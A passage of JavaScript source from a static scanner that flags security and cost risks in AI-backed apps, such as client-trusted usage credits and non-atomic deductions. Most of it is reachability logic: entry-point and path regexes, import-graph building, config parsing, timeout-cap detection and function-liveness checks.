      title: "Usage or credits are trusted from the client",
      severity: "high",
      value: h.value,
      why: "Risk: the amount of AI usage or credit is decided by the browser or taken from the request body, not worked out on the server. Anyone can call the endpoint or function with their own number (zero cost, or a large credit) and use your paid AI for free, and the bill lands on you.",
      fix: "Fix: work out cost on the server from the provider's own usage figures and change the balance only in server code or a security definer function that takes the user from the session (auth.uid()), never an amount from the client; revoke execute on credit functions from anon and authenticated roles. Prove it: call the endpoint or RPC from a signed-in browser session with a forged amount (0, or a negative cost) and assert the balance changes by the server's figure, or the call is refused.",
    });
  }
  if (sel.has("ai-spend.non-atomic-credit")) {
    for (const h of nonAtomicCredit(text, /\.py$/i.test(rel))) add("ai-spend.non-atomic-credit", h.index, {
      title: "Credit is deducted without a transaction or lock",
      severity: "medium",
      value: h.value,
      why: "Risk: the balance is read, then written back as the old value minus the cost, with nothing stopping two requests from doing the same at once. Parallel requests all see the same starting balance, each pays once, and a user with 1 credit left can run many AI calls on it.",
      fix: "Fix: make the deduction one atomic step: an update with a condition (update ... set credits = credits - cost where id = user and credits >= cost, and check one row changed), a database decrement or increment(-cost), or a transaction with a row lock (select ... for update). Prove it: a test fires 10 requests at once for a user with 1 credit and asserts exactly one AI call is made and the balance ends at 0, never below.",
    });
  }
}

// ---- Entry points --------------------------------------------------------------------------------
// Throwaway folders and one-off test scripts that never serve traffic, beyond NOT_SERVED_RE.
// Course and book companion code (chapter folders such as 6.1/ or lesson-3/) and sample folders
// named for what they hold (plugins.samples/, tools-examples/): learning material, not a deployed app.
export const COURSE_PATH_RE =
  /(?:^|\/)(?:\d{1,2}\.\d{1,2}|(?:ch|chap|chapter|lesson|lecture|week|day|unit|part|step)[-_ ]?\d{1,3})(?:[-_ .][^/]*)?\/|(?:^|\/)[\w-]+[._-](?:samples?|examples?)\//i;
// A spike is a throwaway feasibility check; a file named test.js or test.py is a one-off test script.
const SCRATCH_PATH_RE = /(?:^|\/)(?:scratch|tmp|temp|sandbox|experiments?|prototypes?|spikes?|archive|old|backup)\/|(?:^|\/)test(?:[_-][^/]*|\.[a-z]+)$|[_-]test\.[a-z]+$/i;
// Tests can delete rows without that being a deletion path users have; scripts and jobs can.
const TEST_PATH_RE = /(?:^|\/)(?:tests?|__tests__|e2e|spec|fixtures?|mocks?)\/|\.(?:test|spec)\./i;

/** True when `index` sits in a comment, or inside a quoted string opened earlier on the same line. */
function quotedOnLine(text, index) {
  const start = text.lastIndexOf("\n", index - 1) + 1;
  const before = text.slice(start, index);
  if (/^\s*(?:\/\/|#|\*|\/\*)/.test(before)) return true;
  let q = null;
  for (let i = 0; i < before.length; i++) {
    const c = before[i];
    if (c === "\\") { i++; continue; }
    if (q) { if (c === q) q = null; }
    else if (c === '"' || c === "'" || c === "`") q = c;
  }
  // A JSX or Vue attribute value (v-html="...") is code, not data.
  return q === "'" || q === "`" || (q === '"' && !/=\s*"[^"]*$/.test(before));
}
// ---- Reachability: is anything in the project able to run this file? -------------------------------
// The most common false hit of the AI runtime rules was dead code: a client, route or helper that nothing
// imports or calls. A finding of these rules is held per file and released at project level only when
// the file is reachable: imported by a file that is not a test, a framework route or page, a server or
// script entry, or named by a config (package.json main, bin and scripts, Dockerfile, Procfile, HTML).
// When the project has no local import at all, the graph says nothing, so every file counts as reachable.
const REACH_RULES = new Set([
  "ai-privacy.prompt-logged",
  "mcp.http-no-auth",
  "ai-reliability.unvalidated-json",
  "ai-reliability.stream-unhandled",
  "ai-prompt.client-system-prompt",
  "ai-rag.no-tenant-filter",
  "ai-agent.unbounded-loop",
  "ai-output.html",
  "ai-reliability.no-timeout",
]);
const OFFLINE_PATH_RE = /(?:^|\/)(?:[\w.-]*[-_])?(?:evals?|evaluations?|benchmarks?|debug[-_]scripts?)\//i;
// Judged per file (a server, a prompt shipped in a bundle), not per function.
const FILE_LEVEL_RULES = new Set(["mcp.http-no-auth", "ai-prompt.client-system-prompt", "ai-rag.no-tenant-filter"]);
const ENTRY_PATH_RE =
  /(?:^|\/)app\/(?:.*\/)?(?:page|layout|route|template|default|loading|error|not-found|global-error|opengraph-image|twitter-image|icon|sitemap|robots|manifest)\.[cm]?[jt]sx?$|(?:^|\/)(?:src\/)?pages\/|(?:^|\/)routes\/|(?:^|\/)\+(?:page|layout|server|error)(?:\.server)?\.[jt]s$|\+(?:page|layout|error)\.svelte$|^(?:(?:apps|packages)\/[^/]+\/)?api\/|(?:^|\/)supabase\/functions\/|(?:^|\/)netlify\/(?:edge-)?functions\/|^functions\/|(?:^|\/)server\/(?:api|routes|middleware|plugins)\/|(?:^|\/)(?:middleware|instrumentation)\.[cm]?[jt]s$|(?:^|\/)convex\/|(?:^|\/)trigger\/|(?:^|\/)inngest\//;
const ENTRY_NAME_RE = /(?:^|\/)(?:index|main|server|app|cli|worker|bot|handler|lambda_function|wsgi|asgi|manage|__main__|background|content|service-worker|sw)\.[cm]?[jt]sx?$|(?:^|\/)(?:main|server|app|cli|worker|bot|handler|lambda_function|wsgi|asgi|manage|__main__|run|start|tasks|celery|views|urls|admin|models|apps)\.py$/i;
const ENTRY_TEXT_RE =
  /\bif __name__\s*==\s*['"]__main__['"]|\bFastAPI\s*\(|\bFlask\s*\(\s*__name__|@(?:app|bp|blueprint)\.(?:route|get|post|put|patch|delete|websocket)\b|functions_framework|def lambda_handler|^[^\S\n]*import streamlit|\bgr\.(?:Blocks|Interface|ChatInterface)\b|\buvicorn\.run\(|@(?:shared_task|celery\.task|app\.task)\b|\.listen\(\s*[\w.]*(?:port|PORT|\d{2,5})|\bDeno\.serve\(|addEventListener\(\s*['"]fetch['"]|^#!\/usr\/bin\/env (?:node|python|bun|deno)|\bcreateServer\s*\(|@(?:Controller|Resolver|Processor|Cron|WebSocketGateway)\s*\(|chrome\.runtime\.|^[^\S\n]*export\s+default\s*\{[\s\S]{0,400}?\b(?:fetch|scheduled|queue)\s*[(:]/m;
// A file named in a config file: package.json fields and scripts, Dockerfile, Procfile, HTML script tags.
const REF_FILE_RE = /(?:^|\/)(?:package\.json|vercel\.json|netlify\.toml|wrangler\.(?:toml|jsonc?)|Dockerfile[^/]*|Procfile|docker-compose[^/]*\.ya?ml|compose\.ya?ml|app\.ya?ml|pyproject\.toml|setup\.py|setup\.cfg|Makefile|tsup\.config\.[jt]s|vite\.config\.[jt]s|webpack\.config\.[jt]s|manifest\.json|[^/]*\.html?|serverless\.ya?ml|fly\.toml|railway\.json|nixpacks\.toml|\.github\/workflows\/[^/]+\.ya?ml)$/i;

const stripExt = (p) => p.replace(/\.(?:d\.ts|[cm]?[jt]sx?|py|vue|svelte|astro)$/i, "").replace(/\/(?:index|__init__)$/i, "");
function normPath(parts) {
  const out = [];
  for (const p of parts) {
    if (!p || p === ".") continue;
    if (p === "..") out.pop();
    else out.push(p);
  }
  return out.join("/");
}

/** What this file says about the import graph: import keys, entry, and paths named in configs. */
function reachFacts(rel, text) {
  const exact = [];
  const tail = [];
  const dir = rel.includes("/") ? rel.slice(0, rel.lastIndexOf("/")).split("/") : [];
  if (REF_FILE_RE.test(rel)) {
    // Every path-like token in a config: ./server.js, src/index.ts, app.main:app, -m pkg.mod.
    for (const m of text.matchAll(/(?:^|[\s"'=:(,[`])\.?\/?((?:[\w@.-]+\/)*[\w@.-]+\.(?:[cm]?[jt]sx?|py))\b/g)) {
      const p = m[1].replace(/^\.?\//, "");
      tail.push(stripExt(normPath([...dir, ...p.split("/")])), stripExt(p));
      // Built output (dist/server.js) runs the source file of the same name.
      const built = /^(?:dist|build|out|lib|\.output)\/(.+)$/.exec(p);
      if (built) tail.push(stripExt(built[1]));
    }
    for (const m of text.matchAll(/(?:-m\s+|["'\s]|^)((?:[A-Za-z_]\w*\.)*[A-Za-z_]\w*):[A-Za-z_]\w*\b/gm)) if (!/^(?:https?|node|npm|bun|ghcr|docker)$/i.test(m[1])) tail.push(m[1].replace(/\./g, "/"));
    for (const m of text.matchAll(/-m\s+((?:[A-Za-z_]\w*\.)*[A-Za-z_]\w*)/g)) tail.push(m[1].replace(/\./g, "/"));
    // A Databricks App (app.yaml with a command and no App Engine runtime) sits behind workspace OAuth.
    const platformAuth = /(?:^|\/)app\.ya?ml$/.test(rel) && /^command\s*:/m.test(text) && !/^runtime\s*:/m.test(text) ? dirOf(rel) : null;
    return { exact, tail, entry: false, code: false, caps: /(?:^|\/)vercel\.json$/.test(rel) ? vercelCaps(rel, text) : null, crons: /(?:^|\/)vercel\.json$/.test(rel) ? vercelCrons(rel, text) : null, netlify: /(?:^|\/)netlify\.toml$/.test(rel) ? netlifyFunctions(rel, text) : null, pkg: /(?:^|\/)package\.json$/.test(rel) ? packageKind(rel, text) : null, platformAuth, tokens: /\.html?$/i.test(rel) ? nameFacts(text, false).tokens : null, inTry: [], outTry: [], extDir: browserExtensionManifest(rel, text) ? dirOf(rel) : null };
  }
  if (/(?:^|\/)databricks\.ya?ml$/.test(rel)) return { exact, tail, entry: false, code: false, platformAuth: dirOf(rel) };
  if (!CODE_FILE_RE.test(rel)) return null;
  const python = /\.py$/i.test(rel);
  if (python) {
    for (const m of text.matchAll(/^[ \t]*from[ \t]+(\.*)([\w.]*)[ \t]+import[ \t]+(\([^)]*\)|[^\n#]+)/gm)) {
      const names = m[3].replace(/[()]/g, "").split(",").map((s) => s.trim().split(/\s+as\s+/)[0].trim()).filter((s) => /^\w+$/.test(s));
      const mod = m[2] ? m[2].split(".") : [];
      if (m[1]) {
        const base = dir.slice(0, Math.max(0, dir.length - (m[1].length - 1)));
        const p = normPath([...base, ...mod]);
        if (p) exact.push(p);
        for (const n of names) exact.push(normPath([...base, ...mod, n]));
      } else if (mod.length) {
        tail.push(mod.join("/"));
        for (const n of names) tail.push([...mod, n].join("/"));
      }
    }
    for (const m of text.matchAll(/^[ \t]*import[ \t]+([\w., \t]+)/gm)) for (const s of m[1].split(",")) { const n = s.trim().split(/\s+as\s+/)[0].trim(); if (/^[\w.]+$/.test(n)) tail.push(n.replace(/\./g, "/")); }
    // uvicorn.run("app.main:app"), import_module("pkg.mod"), Celery include=["pkg.tasks"].
    for (const m of text.matchAll(/["']((?:[A-Za-z_]\w*\.)*[A-Za-z_]\w*)(?::[A-Za-z_]\w*)?["']/g)) if (m[1].includes(".") || /:/.test(m[0])) tail.push(m[1].replace(/\./g, "/"));
  } else {
    const specs = [];
    // Type-only imports are erased at build time: they do not load the file.
    const code = text.replace(/\b(?:import|export)\s+type\s+[^;'"]*?from\s*['"][^'"\n]+['"]/g, "");
    for (const m of code.matchAll(/\b(?:from|import)\s*['"]([^'"\n]+)['"]|\b(?:import|require|require\.resolve)\s*\(\s*['"`]([^'"`\n]+)['"`]|new\s+URL\(\s*['"](\.[^'"\n]+)['"]|\bsrc\s*=\s*["'](\.?\.?\/[^"'\n]+\.[cm]?[jt]sx?)["']/g)) specs.push(m[1] || m[2] || m[3] || m[4]);
    for (const s of specs) {
      if (s.startsWith(".")) exact.push(stripExt(normPath([...dir, ...s.split("/")])));
      else if (/^(?:@\/|~\/|#\/|\$lib\/|@@\/|~~\/|src\/|@src\/|@app\/|@lib\/|@components\/|@server\/)/.test(s)) tail.push(stripExt(s.replace(/^(?:@\/|~\/|#\/|\$lib\/|@@\/|~~\/|@src\/|@app\/|@lib\/|@components\/|@server\/)/, "").replace(/^src\//, "")));
      else if (s.startsWith("/")) tail.push(stripExt(s.slice(1)));
      else {
        // A bare specifier with a subpath (workspace packages, baseUrl paths): match on the subpath.
        const parts = s.split("/");
        const sub = s.startsWith("@") ? parts.slice(2) : parts.slice(1);
        if (sub.length) tail.push(stripExt(sub.join("/")));
        if (!s.startsWith("@") && parts.length > 1) tail.push(stripExt(s));
      }
    }
  }
  const entry = ENTRY_PATH_RE.test(rel) || ENTRY_NAME_RE.test(rel) || ENTRY_TEXT_RE.test(text);
  const { tokens, inTry, outTry } = nameFacts(text, python);
  const httpAuth = HTTP_AUTH_CHECK_RE.test(text);
  const nest = NEST_PROVIDER_RE.test(text);
  const nestCap = NEST_TIMEOUT_RE.test(text)
    ? { interceptor: shortNestTimeout(text), global: /useGlobalInterceptors\([^;]{0,400}?\bTimeout\w*Interceptor\b/.test(text) || /APP_INTERCEPTOR[\s\S]{0,200}Timeout\w*Interceptor/.test(text) }
    : null;
  // Browser-side markers: a client component, a Vue or Svelte component, an Ink terminal UI.
  // A comment body never crosses its own close, so leading comment blocks cannot backtrack exponentially.
  const client = /^\s*(?:\/\/[^\n]*\n\s*|\/\*(?:[^*]|\*(?!\/))*\*\/\s*)*['"]use client['"]/.test(text) || /\.(?:vue|svelte)$/i.test(rel) && !/\.server\./.test(rel);
  const ink = /from ['"]ink['"]|require\(\s*['"]ink['"]\s*\)/.test(text);
  // Functions here that sanitize their input (renderMarkdown passing marked output through DOMPurify).
  const sanitizers = [];
  if (/DOMPurify|sanitiz|purify|bleach|nh3|escape_?html/i.test(text)) {
    let n = 0;
    for (const m of text.matchAll(/(?:^|[\s;])(?:export\s+)?(?:async\s+)?function\s+([A-Za-z_$][\w$]*)\s*\(|(?:^|[\s;])(?:export\s+)?(?:const|let)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:async\s*)?\([^)]*\)\s*=>|^def\s+(\w+)\s*\(/gm)) {
      const name = m[1] || m[2] || m[3];
      if (++n > 300) break;
      if (sanitizers.length < 50 && sanitizingHelper(text, name)) sanitizers.push(name);
    }
  }
  // Wait caps for the files this one imports: its own short cap, nobody waiting on it, a raw @Res()
  // response (which a Nest interceptor cannot close), and Firebase functions' timeoutSeconds.
  const wait = {
    cap: shortMaxDuration(text) || SHORT_CAP_RE.test(text),
    none: NOT_WAITED_PATH_RE.test(rel) || NOT_WAITED_TEXT_RE.test(text),
    res: /@Res\s*\(/.test(text),
    fb: /['"]firebase-functions(?:\/[\w/]+)?['"]/.test(text) ? firebaseWaits(text) : null,
  };
  return { exact: [...new Set(exact)], tail: [...new Set(tail.filter(Boolean))], entry, code: true, test: TEST_PATH_RE.test(rel) || NOT_SERVED_RE.test(rel), nest, nestCap, client, ink, httpAuth, tokens, inTry, outTry, sanitizers, wait };
}

const dirOf = (rel) => (rel.includes("/") ? rel.slice(0, rel.lastIndexOf("/") + 1) : "");

const CALL_KEYWORDS = new Set(["if", "for", "while", "switch", "catch", "return", "function", "def", "await", "typeof", "with", "elif", "print", "super", "import", "require"]);
/**
 * Names in a file: every identifier it mentions (with a count), and which names it calls inside a
 * try block or outside one. A definition (function f(, def f(, a method header) is not a call.
 */
function nameFacts(text, python) {
  const tokens = new Map();
  for (const m of text.matchAll(/[A-Za-z_$][\w$]{2,}/g)) tokens.set(m[0], (tokens.get(m[0]) || 0) + 1);
  const tries = [];
  if (python) for (const m of text.matchAll(/^[ \t]*try\s*:/gm)) { const b = pyBlock(text, m.index); tries.push([m.index, b.end]); }
  else for (const m of text.matchAll(/\btry\s*\{/g)) { const open = m.index + m[0].length - 1; const close = matchClose(text, open, 60000); if (close !== -1) tries.push([open, close]); }
  const inTry = new Set();
  const outTry = new Set();
  for (const m of text.matchAll(/(?<![\w$])([A-Za-z_$][\w$]*)\s*\(/g)) {
    const name = m[1];
    if (CALL_KEYWORDS.has(name)) continue;
    const before = text.slice(Math.max(0, m.index - 12), m.index);
    if (/(?:function\s*\*?|def|class|new)\s+$/.test(before)) continue;
    // A method header: the name starts its line and the line ends by opening a block.
    const ls = text.lastIndexOf("\n", m.index - 1) + 1;
    if (/^[ \t]*(?:(?:public|private|protected|static|override|async|get|set)\s+)*\*?\s*$/.test(text.slice(ls, m.index))) {
      const le = text.indexOf("\n", m.index);
      if (/[{:]\s*$/.test(text.slice(m.index, le === -1 ? text.length : le))) continue;
    }
    (tries.some(([a, b]) => m.index > a && m.index < b) ? inTry : outTry).add(name);
  }
  return { tokens, inTry: [...inTry], outTry: [...outTry] };
}

/** The innermost named function around an index: { name, kind, decorated, defaultExport } or null. */
function namedFunctionAt(text, index, python, fns) {
  const f = fns.filter((x) => x.start < index && x.end > index).sort((a, b) => b.start - a.start)[0];
  if (!f || !f.name) return null;
  const head = text.slice(f.start, f.start + 200);
  const ls = text.lastIndexOf("\n", f.start - 1) + 1;
  const linePrefix = text.slice(ls, f.start);
  const kind = python ? "def"
    : /^(?:async\s+)?function\b/.test(head) ? "decl"
    : /^(?:const|let|var)\s/.test(head) ? "const"
    : /^[\w$]+\s*:/.test(head) ? "prop"
    : /^\(/.test(head) ? "inline"
    : "method";
  // A decorator on the line above registers the function with a framework (routes, tasks, tools).
  const prev = text.slice(Math.max(0, ls - 300), ls).split("\n").slice(-4).join("\n");
  const decorated = /^[ \t]*@[\w.]+/m.test(prev.split("\n").filter((l) => l.trim()).slice(-1)[0] || "");
  const defaultExport = /export\s+default\s*$/.test(linePrefix) || /^\s*export\s+default\b/.test(linePrefix);
  // A top-level JS declaration with no export anywhere in the file is private to it.
  const local = !python && (kind === "decl" || kind === "const") && !/\S/.test(linePrefix) && !/^(?:export|module|exports)\b/.test(head)
    && !new RegExp(String.raw`\bexport\s*\{[^}]*\b${escapeRe(f.name)}\b|\bexport\s+default\s+${escapeRe(f.name)}\b|\bexports\.${escapeRe(f.name)}\b|module\.exports\b`).test(text);
  return { name: f.name, kind, decorated, defaultExport, local };
}

// Names a framework calls by convention, never by a reference in the project.
const FRAMEWORK_FN_RE = /^(?:GET|POST|PUT|PATCH|DELETE|HEAD|OPTIONS|handler|default|main|loader|action|middleware|load|generateMetadata|generateStaticParams|getServerSideProps|getStaticProps|getStaticPaths|render|constructor|ngOnInit|componentDidMount|componentDidUpdate|setup|run|execute|handle|call|invoke|__call__|__init__|lifespan|startup|shutdown|on_\w+|on[A-Z]\w*|fetch|scheduled|queue|email)$/;
// Code that checks a caller's credential on an incoming request (not one that sends its own key out).
const HTTP_AUTH_CHECK_RE =
  /requireBearerAuth|withMcpAuth|verifyToken|verify_token|verifyAccessToken|jwtVerify|jwt\.verify|timingSafeEqual|compare_digest|WWW-Authenticate|oauth-protected-resource|protectedResource|getServerSession|clerkMiddleware|\bcurrentUser\(\)|headers\.get\(\s*['"]authorization['"]|headers\[\s*['"]authorization['"]\s*\]|headers\.authorization\b|request\.headers\.get\(\s*["']Authorization["']|paymentMiddleware|x402|requirePayment|validateApiKey|checkApiKey|verifyApiKey/i;

/** The front-end framework a package.json declares, if any, and the folder it covers. */
function packageKind(rel, text) {
  let pkg;
  try { pkg = JSON.parse(text); } catch { return null; }
  if (!pkg || typeof pkg !== "object") return null;
  const deps = { ...(pkg.dependencies || {}), ...(pkg.devDependencies || {}), ...(pkg.peerDependencies || {}) };
  const has = (n) => Object.prototype.hasOwnProperty.call(deps, n);
  const dir = rel.includes("/") ? rel.slice(0, rel.lastIndexOf("/") + 1) : "";
  const kind = has("next") ? "next"
    : has("nuxt") || has("@sveltejs/kit") || has("@remix-run/react") || has("@react-router/dev") || has("astro") ? "ssr"
    : has("vite") || has("react-scripts") || has("@angular/core") || has("expo") || has("react-native") || has("parcel") || has("@vue/cli-service") || has("react-dom") || has("plasmo") || has("wxt") ? "spa"
    : has("ink") || (pkg.engines && pkg.engines.vscode) || has("electron") ? "local"
    : ["express", "fastify", "hono", "koa", "@nestjs/core", "@hapi/hapi", "elysia"].some(has) ? "server"
    : "unknown";
  // A browser extension: its own pages run under the extension CSP, which blocks inline script.
  const ext = has("wxt") || has("plasmo") || has("@crxjs/vite-plugin");
  // A command-line tool (a bin entry with a terminal UI or argument parser): its own source runs in Node,
  // even when the package also builds a dashboard.
  const cli = !!pkg.bin && ["ink", "commander", "yargs", "@oclif/core", "cac", "meow", "citty"].some(has);
  // A published command-line package: a bin, no web framework, not private (a private workspace package
  // with a bin is often a server's admin CLI), and no script that starts a server.
  const scripts = pkg.scripts && typeof pkg.scripts === "object" ? Object.values(pkg.scripts).join("\n") : "";
  const binTool = kind === "unknown" && !!pkg.bin && !pkg.private && !/\bserver?\b|\bserve\b|\bgateway\b|\bdaemon\b/i.test(scripts);
  return { dir, kind, ext, cli, binTool };
}

// Framework caps on the wait, declared outside the file that makes the call.
const NEST_PROVIDER_RE = /@(?:Injectable|Controller|Resolver)\s*\(/;
const NEST_TIMEOUT_RE = /NestInterceptor|useGlobalInterceptors|APP_INTERCEPTOR/;
/** A Nest interceptor that applies an rxjs timeout() of a minute or less. */
function shortNestTimeout(text) {
  if (!/implements\s+NestInterceptor/.test(text)) return false;
  const m = /\btimeout\(\s*(?:([\d_]+)|(?:this\.)?([A-Za-z_$][\w$]*))\s*\)/.exec(text);
  if (!m) return false;
  // timeout(this.TIMEOUT_MS) or timeout(LIMIT): the constant's value, declared in the same file.
  const v = m[1] || (new RegExp(`\\b${m[2].replace(/\$/g, "\\$")}\\s*(?::\\s*number\\s*)?=\\s*([\\d_]+)\\s*[;,\\n]`).exec(text) || [])[1];
  return !!v && parseInt(v.replace(/_/g, ""), 10) <= 60000;
}
/** A config glob (vercel.json functions, netlify.toml) as a regular expression source, relative to base. */
function globSource(base, glob) {
  const re = glob
    .replace(/^\.?\//, "")
    .replace(/[.+^$()|[\]\\]/g, "\\$&")
    .replace(/\{([^}]*)\}/g, (m, a) => "(?:" + a.split(",").join("|") + ")")
    .replace(/\*\*$/, "\u0002")
    .replace(/\*\*\/?/g, "\u0001")
    .replace(/\*/g, "[^/]*")
    .replace(/\u0001/g, "(?:.*/)?")
    .replace(/\u0002/g, ".*");
  return base.replace(/[.+^$()|[\]\\]/g, "\\$&") + re;
}
/** vercel.json functions entries as [glob as regex source, maxDuration seconds], relative to the file. */
/** A browser extension manifest whose pages keep the default CSP (no inline script allowed). */
function browserExtensionManifest(rel, text) {
  return /(?:^|\/)manifest\.json$/.test(rel) && /"manifest_version"\s*:\s*[23]\b/.test(text) && !/unsafe-inline/.test(text);
}

function vercelCaps(rel, text) {
  let cfg;
  try { cfg = JSON.parse(text); } catch { return null; }
  const fns = cfg && typeof cfg.functions === "object" ? cfg.functions : null;
  if (!fns) return null;
  const base = dirOf(rel);
  const out = [];
  for (const [glob, v] of Object.entries(fns)) {
    if (!v || typeof v.maxDuration !== "number") continue;
    out.push([globSource(base, glob), v.maxDuration]);
  }
  return out.length ? out : null;
}
/** vercel.json crons: the route files a schedule calls, as regex sources. Nobody waits on them. */
function vercelCrons(rel, text) {
  let cfg;
  try { cfg = JSON.parse(text); } catch { return null; }
  if (!cfg || !Array.isArray(cfg.crons)) return null;
  const base = dirOf(rel).replace(/[.+^$()|[\]\\]/g, "\\$&");
  const out = [];
  for (const c of cfg.crons) {
    const p = c && typeof c.path === "string" ? c.path.split("?")[0].replace(/^\/+|\/+$/g, "") : "";
    if (!p || !/^[\w./[\]-]+$/.test(p)) continue;
    const route = p.replace(/[.+^$()|[\]\\]/g, "\\$&");
    out.push(`${base}(?:src/)?(?:app/|pages/)?${route}(?:/route|/index)?\\.[cm]?[jt]sx?`);
  }
  return out.length ? out : null;
}
/** netlify.toml: the functions folder (netlify/functions unless [build] or [functions] names another). */
function netlifyFunctions(rel, text) {
  const m = /^[^\S\n]*(?:functions|directory)\s*=\s*["']([^"'\n]+)["']/m.exec(text);
  return globSource(dirOf(rel), (m ? m[1] : "netlify/functions").replace(/\/+$/, "") + "/");
}
// Netlify cuts a synchronous function off after 10 seconds (26 at most when raised), an Edge Function
// after 40; a -background function answers 202 at once and nobody waits on it.
const NETLIFY_FN_RE = /(?:^|\/)netlify\/(?:edge-)?functions\//;
/** Firebase callable and HTTP functions in a file: their timeoutSeconds (default 60) and what they call. */
function firebaseWaits(text) {
  const g = /setGlobalOptions\s*\(\s*\{[^}]*\btimeoutSeconds\s*:\s*(\d+)/.exec(text);
  const def = g ? parseInt(g[1], 10) : 60;
  const spans = [];
  for (const m of text.matchAll(/\b(?:onCall|onRequest|onCallGenkit)\s*\(/g)) {
    const open = m.index + m[0].length - 1;
    const close = matchClose(text, open, 200000);
    if (close === -1) continue;
    const after = text.slice(open + 1, open + 800);
    let opts = "";
    if (/^\s*\{/.test(after)) { const o = after.indexOf("{"); const c = matchClose(after, o, 800); opts = after.slice(o, c === -1 ? 800 : c + 1); }
    let t = /\btimeoutSeconds\s*:\s*(\d+)/.exec(opts);
    // Firebase v1: functions.runWith({ timeoutSeconds }).https.onCall(handler)
    if (!t) { const rw = /runWith\s*\(\s*\{([^}]*)\}\s*\)\s*\.\s*(?:region\([^)]*\)\s*\.\s*)?https\s*\.\s*$/.exec(text.slice(Math.max(0, m.index - 400), m.index)); t = rw && /\btimeoutSeconds\s*:\s*(\d+)/.exec(rw[1]); }
    spans.push([open, close, t ? parseInt(t[1], 10) : def]);
  }
  const inside = {};
  const outside = new Set();
  for (const c of text.matchAll(/(?<![\w$])([A-Za-z_$][\w$]*)\s*\(/g)) {
    if (CALL_KEYWORDS.has(c[1]) || /(?:function\s*\*?|new|class)\s+$/.test(text.slice(Math.max(0, c.index - 12), c.index))) continue;
    const s = spans.filter(([a, b]) => c.index > a && c.index < b);
    if (s.length) inside[c[1]] = Math.max(inside[c[1]] || 0, ...s.map((x) => x[2]));
    else outside.add(c[1]);
  }
  return { inside, outside: [...outside] };
}
/**
 * True when a no-timeout finding's file sits behind a cap of a minute or less set elsewhere: a
 * vercel.json maxDuration, a global Nest timeout interceptor, a Netlify function, or, for a module,
 * every route or job that imports it (Vercel crons and other jobs nobody waits on count as covered).
 */
function cappedElsewhere(perFile, graph) {
  const caps = [];
  const crons = [];
  const netlify = [];
  let nestInterceptor = false, nestGlobal = false;
  const compile = (src) => { try { return new RegExp("^" + src + "$"); } catch { return null; } };
  for (const f of perFile) {
    const r = f.reach;
    if (!r) continue;
    if (r.caps) for (const [re, s] of r.caps) { const x = compile(re); if (x) caps.push([x, s]); }
    if (r.crons) for (const re of r.crons) { const x = compile(re); if (x) crons.push(x); }
    if (r.netlify) { const x = compile(r.netlify + ".*"); if (x) netlify.push(x); }
    if (r.nestCap) { nestInterceptor ||= r.nestCap.interceptor; nestGlobal ||= r.nestCap.global; }
  }
  const vercelCap = (file) => { const cap = caps.find(([re]) => re.test(file)); return !!cap && cap[1] <= 60; };
  const netlifyFn = (file) => NETLIFY_FN_RE.test(file) || netlify.some((re) => re.test(file));
  // This file, on its own, is capped at a minute or less, or nobody waits on it.
  const self = (f) => {
    const w = f.reach && f.reach.wait;
    return vercelCap(f.file) || netlifyFn(f.file) || crons.some((re) => re.test(f.file)) || !!(w && (w.cap || w.none));
  };
  const users = (f) => graph.importers(f).filter((i) => i.reach && i.reach.code && !i.reach.test);
  // Every importer that names this function (or every importer) is capped, directly or through its own importers.
  // names: the function holding the call and the functions in its file that call it.
  const covered = (f, names, depth, seen) => {
    let ups = users(f);
    if (names) { const named = ups.filter((i) => i.reach.tokens && names.some((n) => i.reach.tokens.has(n))); if (named.length) ups = named; }
    if (!ups.length) return false;
    return ups.every((i) => {
      if (self(i)) return true;
      const fb = i.reach.wait && i.reach.wait.fb;
      if (names && fb) {
        const used = names.filter((n) => fb.inside[n] || fb.outside.includes(n));
        if (used.length && used.every((n) => fb.inside[n] && fb.inside[n] <= 60 && !fb.outside.includes(n))) return true;
      }
      // An uncapped route has no importers, so it ends here; a barrel index.ts passes on to its own importers.
      // A file already settled keeps its answer; one still being settled (an import cycle) adds nothing new.
      if (seen.has(i)) return seen.get(i);
      if (depth >= 4) return false;
      seen.set(i, true);
      const r = covered(i, null, depth + 1, seen);
      seen.set(i, r);
      return r;
    });
  };
  return (f, fn) => {
    if (f.reach && f.reach.nest && nestInterceptor && nestGlobal && !graph.importers(f).some((i) => i.reach && i.reach.wait && i.reach.wait.res)) return true;
    if (vercelCap(f.file) || netlifyFn(f.file) || crons.some((re) => re.test(f.file))) return true;
    // An entry file (a route, a functions/ folder) counts only through a helper other files call, never its handler.
    const helper = !f.reach.entry || (fn && !FRAMEWORK_FN_RE.test(fn.name));
    return !!(f.reach && helper && graph.informative && covered(f, fn ? [fn.name, ...(fn.via || [])] : null, 0, new Map([[f, true]])));
  };
}

const SERVER_DIR_RE = /(?:^|\/)(?:api|server|servers|backend|functions|supabase|netlify|lambda|workers?|actions|cron|jobs?)\//i;
/**
 * Does this file end up in the JavaScript a browser downloads? A client component ('use client', Vue,
 * Svelte) does; in a Next.js app any other module does only when a client component imports it (or
 * it is a pages/ component); in a Vite, CRA, Angular or Expo app any file outside server folders does;
 * an Ink CLI, an editor extension, Electron's main side or a plain Node server does not.
 */
function browserBundle(perFile, graph) {
  const pkgs = perFile.filter((f) => f.reach && f.reach.pkg).map((f) => f.reach.pkg).sort((a, b) => b.dir.length - a.dir.length);
  return (f, weak) => {
    const r = f.reach;
    if (!r || r.ink) return false;
    if (r.client) return true;
    const pkg = pkgs.find((p) => f.file.startsWith(p.dir));
    if (!pkg || pkg.kind === "unknown") return !weak;
    if (pkg.kind === "local" || pkg.kind === "server" || (pkg.cli && pkg.kind !== "next")) return false;
    const rest = f.file.slice(pkg.dir.length);
    if (SERVER_DIR_RE.test(rest) || /\.server\.|(?:^|\/)route\.[cm]?[jt]sx?$/.test(rest)) return false;
    if (pkg.kind === "spa") return true;
    if (pkg.kind === "next" && /(?:^|\/)pages\/(?!api\/).*\.[jt]sx$/.test(rest)) return true;
    return graph.importers(f).some((i) => i.reach && i.reach.client);
  };
}

/**
 * Function-level liveness from the per-file name facts. A named function (declaration, const arrow,
 * method, def) is dead when no file other than tests mentions its name beyond its own definition, it
 * has no decorator, is not a default export, and is not a name frameworks call by convention.
 */
function functionLiveness(perFile, graph) {
  const files = perFile.filter((f) => f.reach && f.reach.tokens);
  const real = files.filter((f) => !f.reach.test);
  return {
    dead(f, fn) {
      if (!graph.informative || !f.reach.tokens) return false;
      if (!["decl", "const", "method", "def"].includes(fn.kind) || fn.decorated || fn.defaultExport || FRAMEWORK_FN_RE.test(fn.name)) return false;
      if ((f.reach.tokens.get(fn.name) || 0) > 1) return false;
